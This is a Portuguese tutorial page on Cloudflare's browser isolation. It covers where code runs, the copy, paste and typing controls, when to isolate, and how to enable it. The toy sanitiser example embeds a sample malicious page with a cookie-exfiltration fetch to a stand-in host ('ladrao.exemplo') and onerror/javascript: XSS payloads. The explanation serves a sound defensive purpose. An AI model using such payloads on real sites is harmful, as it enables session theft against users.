> [!definicao]
>
> No **isolamento de navegador**, a página **não é executada no seu computador**. Um navegador na nuvem da Cloudflare abre o site e manda para você **só o resultado na tela**. Se o site tiver código malicioso, ele roda longe, numa sessão que é apagada no fim.

> [!analogia] O aquário das arraias
>
> Você vê a arraia nadar a um palmo do rosto. Ela mexe o ferrão, e nada acontece, porque **existe um vidro no meio**. O passeio é o mesmo, e o perigo ficou do outro lado.

```animacao
vidro-do-aquario-cloudflare
```

## Onde cada coisa acontece

| | Navegação comum | Com isolamento |
| --- | --- | --- |
| O JavaScript do site roda | No seu computador | Num servidor da Cloudflare |
| O que chega até você | HTML, código e arquivos | Instruções de **desenho** |
| Um código malicioso atinge | O seu navegador | Um navegador descartável |
| Ao fechar a aba | Ficam cookies e arquivos | A sessão é apagada |

## A ideia em código

Este programa faz o papel do navegador remoto de um jeito bem reduzido: ele lê a página, **descarta o que é código** e devolve só uma lista de textos para desenhar.

```js remoto.mjs
const pagina = `
  <h1>Promoção relâmpago</h1>
  <p>Seu computador ganhou um prêmio.</p>
  <script>fetch("https://ladrao.exemplo/?c=" + document.cookie)</script>
  <img src="x" onerror="instalar()">
  <a href="javascript:instalar()">Clique aqui</a>`;

function desenhar(html) {
  const semCodigo = html.replace(/<script[\s\S]*?<\/script>/g, "");
  return [...semCodigo.matchAll(/<(h1|p|a)[^>]*>([^<]*)</g)].map(([, tipo, texto]) => ({ tipo, texto }));
}
const recebido = desenhar(pagina);
console.log(recebido);
console.log("tem código no que chegou?", /script|onerror|javascript:/i.test(JSON.stringify(recebido)));
```

```text o que chega ao aparelho
[
  { tipo: 'h1', texto: 'Promoção relâmpago' },
  { tipo: 'p', texto: 'Seu computador ganhou um prêmio.' },
  { tipo: 'a', texto: 'Clique aqui' }
]
tem código no que chegou? false
```

O produto real vai muito além: ele executa a página inteira num navegador completo e transmite os comandos de desenho. O site funciona, com vídeo e formulário. O princípio é o mesmo do exemplo: **código não atravessa**.

## O que dá para proibir

A mesma camada controla o que a pessoa faz na página:

| Ação | Exemplo de uso |
| --- | --- |
| Copiar da página para o computador | O contratado consulta o cliente, e não leva a lista |
| Colar na página | Ninguém cola código da empresa numa IA pública |
| Baixar e enviar arquivos | Bloqueado em sites desconhecidos |
| Digitar | Um site suspeito vira **só leitura**: não há como entregar a senha |
| Imprimir | Bloqueado em relatórios internos |

O bloqueio de digitação é forte contra golpes. A pessoa pode ter acreditado na página falsa, e mesmo assim **não consegue** escrever a senha nela.

## Quando usar

```ramos
Isolar, bloquear ou liberar?
Pense na chance de perigo e na necessidade de abrir
É golpe conhecido -> bloqueie no DNS
É desconhecido e às vezes o trabalho precisa -> isole
É um sistema interno aberto por alguém de fora -> isole e proíba copiar
É um site de confiança usado o dia todo -> libere
```

Isolar **tudo** é possível, e a própria documentação mostra a regra. Na prática, começar pelo grupo "desconhecido ou recém-criado" dá quase todo o ganho com menos reclamações.

## Como se liga

O isolamento é uma ação das [regras HTTP do Gateway](/conceitos/gateway-filtro-de-rede-e-http): no lugar de *Block*, escolha **Isolate**. Ele depende da inspeção de HTTPS. Duas formas de chegar até ele:

- **pelo cliente**: a pessoa navega normalmente, e as páginas da regra abrem isoladas;
- **por endereço**: o site é aberto dentro de `https://nome-do-time.cloudflareaccess.com/browser/`, sem instalar nada. Serve para o computador de um parceiro.

Em dezembro de 2026, a documentação diz que ele é um **adicional** dos planos Pay-as-you-go e Enterprise. O valor não aparece na página pública de preços que consultamos.

> [!nao] Login central precisa ir junto
>
> O navegador remoto não recebe os cookies do seu. Se o site isolado usa o login do Google, por exemplo, a página de login também precisa abrir isolada. Do contrário, a pessoa entra e continua "deslogada".

> [!atencao] Isolar não é julgar
>
> O vidro impede que o código chegue ao computador. Ele não diz se o site é honesto. Uma loja falsa aberta em isolamento continua vendendo o que não entrega, se a pessoa puder digitar o cartão.
